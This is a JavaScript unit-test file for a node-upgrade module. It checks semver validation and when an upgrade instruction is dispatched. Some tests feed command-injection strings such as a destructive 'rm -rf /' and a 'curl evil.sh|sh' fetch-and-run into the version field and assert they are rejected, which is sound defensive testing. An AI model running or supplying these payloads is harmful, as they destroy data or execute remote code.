import assert from "node:assert/strict";
import { test } from "node:test";
import { derivePendingNodeUpgrade, parseNodeVersion } from "./index.js";

/**
 * derivePendingNodeUpgrade 状态矩阵（node-version-upgrade AC-13 · ADR-014 决策 9）。
 * 纯函数，memory + PG 双后端共享，故在此单点钉死语义。
 */
test("parseNodeVersion: 白名单只放 semver，注入与脏值一律 null", () => {
  assert.equal(parseNodeVersion("0.1.17"), "0.1.17");
  assert.equal(parseNodeVersion("1.2.3-rc.1"), "1.2.3-rc.1");
  assert.equal(parseNodeVersion("  0.1.17  "), "0.1.17");
  // AC-10 注入面：任何非 semver 形状都不得通过
  assert.equal(parseNodeVersion("1.0.0; rm -rf /"), null);
  assert.equal(parseNodeVersion("1.0.0 && curl evil.sh|sh"), null);
  assert.equal(parseNodeVersion("latest"), null);
  assert.equal(parseNodeVersion("1.0"), null);
  assert.equal(parseNodeVersion(""), null);
  assert.equal(parseNodeVersion(undefined), null);
  assert.equal(parseNodeVersion(null), null);
  assert.equal(parseNodeVersion(17), null);
  assert.equal(parseNodeVersion({ version: "1.0.0" }), null);
});

test("derivePendingNodeUpgrade: 无期望版本 → 无 pending（升级是显式动作）", () => {
  assert.equal(derivePendingNodeUpgrade({ currentVersion: "0.1.16" }), null);
  assert.equal(derivePendingNodeUpgrade({ desiredVersion: null, currentVersion: "0.1.16" }), null);
  assert.equal(derivePendingNodeUpgrade({ desiredVersion: "", currentVersion: "0.1.16" }), null);
});

test("derivePendingNodeUpgrade: 期望版本非法 → 无 pending（不派发注定失败的指令）", () => {
  assert.equal(
    derivePendingNodeUpgrade({ desiredVersion: "1.0.0; rm -rf /", currentVersion: "0.1.16" }),
    null,
  );
  assert.equal(derivePendingNodeUpgrade({ desiredVersion: "latest" }), null);
});

test("derivePendingNodeUpgrade: 期望 == 当前 → 幂等跳过", () => {
  assert.equal(
    derivePendingNodeUpgrade({ desiredVersion: "0.1.17", currentVersion: "0.1.17" }),
    null,
  );
});

test("derivePendingNodeUpgrade: 期望 != 当前 → pending（含节点未上报版本的老节点）", () => {
  assert.deepEqual(derivePendingNodeUpgrade({ desiredVersion: "0.1.17", currentVersion: "0.1.16" }), {
    version: "0.1.17",
  });
  // 老节点从未上报版本（version null）：仍应派发，不能因为「不知道当前版本」就不升级
  assert.deepEqual(derivePendingNodeUpgrade({ desiredVersion: "0.1.17", currentVersion: null }), {
    version: "0.1.17",
  });
  assert.deepEqual(derivePendingNodeUpgrade({ desiredVersion: "0.1.17" }), { version: "0.1.17" });
  // 降级同路径（非目标里写明：降级 = 升级到更老版本号）
  assert.deepEqual(derivePendingNodeUpgrade({ desiredVersion: "0.1.16", currentVersion: "0.1.17" }), {
    version: "0.1.16",
  });
});

test("derivePendingNodeUpgrade: 已成功（installed / 待重启）→ 不再派发", () => {
  const base = { desiredVersion: "0.1.17", currentVersion: "0.1.16" };
  assert.equal(
    derivePendingNodeUpgrade({ ...base, lastResult: { version: "0.1.17", status: "installed" } }),
    null,
  );
  assert.equal(
    derivePendingNodeUpgrade({
      ...base,
      lastResult: { version: "0.1.17", status: "installed-restart-required" },
    }),
    null,
  );
});

test("derivePendingNodeUpgrade: failed 分两族——noRetry 不重试，瞬态下周期重试", () => {
  const base = { desiredVersion: "0.1.17", currentVersion: "0.1.16" };
  // 权限不足 / 版本非法 → noRetry，需人工介入
  assert.equal(
    derivePendingNodeUpgrade({
      ...base,
      lastResult: { version: "0.1.17", status: "failed", noRetry: true },
    }),
    null,
  );
  // 网络等瞬态失败 → 自动重试
  assert.deepEqual(
    derivePendingNodeUpgrade({
      ...base,
      lastResult: { version: "0.1.17", status: "failed", noRetry: false },
    }),
    { version: "0.1.17" },
  );
  assert.deepEqual(
    derivePendingNodeUpgrade({ ...base, lastResult: { version: "0.1.17", status: "failed" } }),
    { version: "0.1.17" },
  );
});

test("derivePendingNodeUpgrade: 期望版本改到新版本 → 旧结果不再阻塞", () => {
  assert.deepEqual(
    derivePendingNodeUpgrade({
      desiredVersion: "0.1.18",
      currentVersion: "0.1.16",
      lastResult: { version: "0.1.17", status: "failed", noRetry: true },
    }),
    { version: "0.1.18" },
  );
});
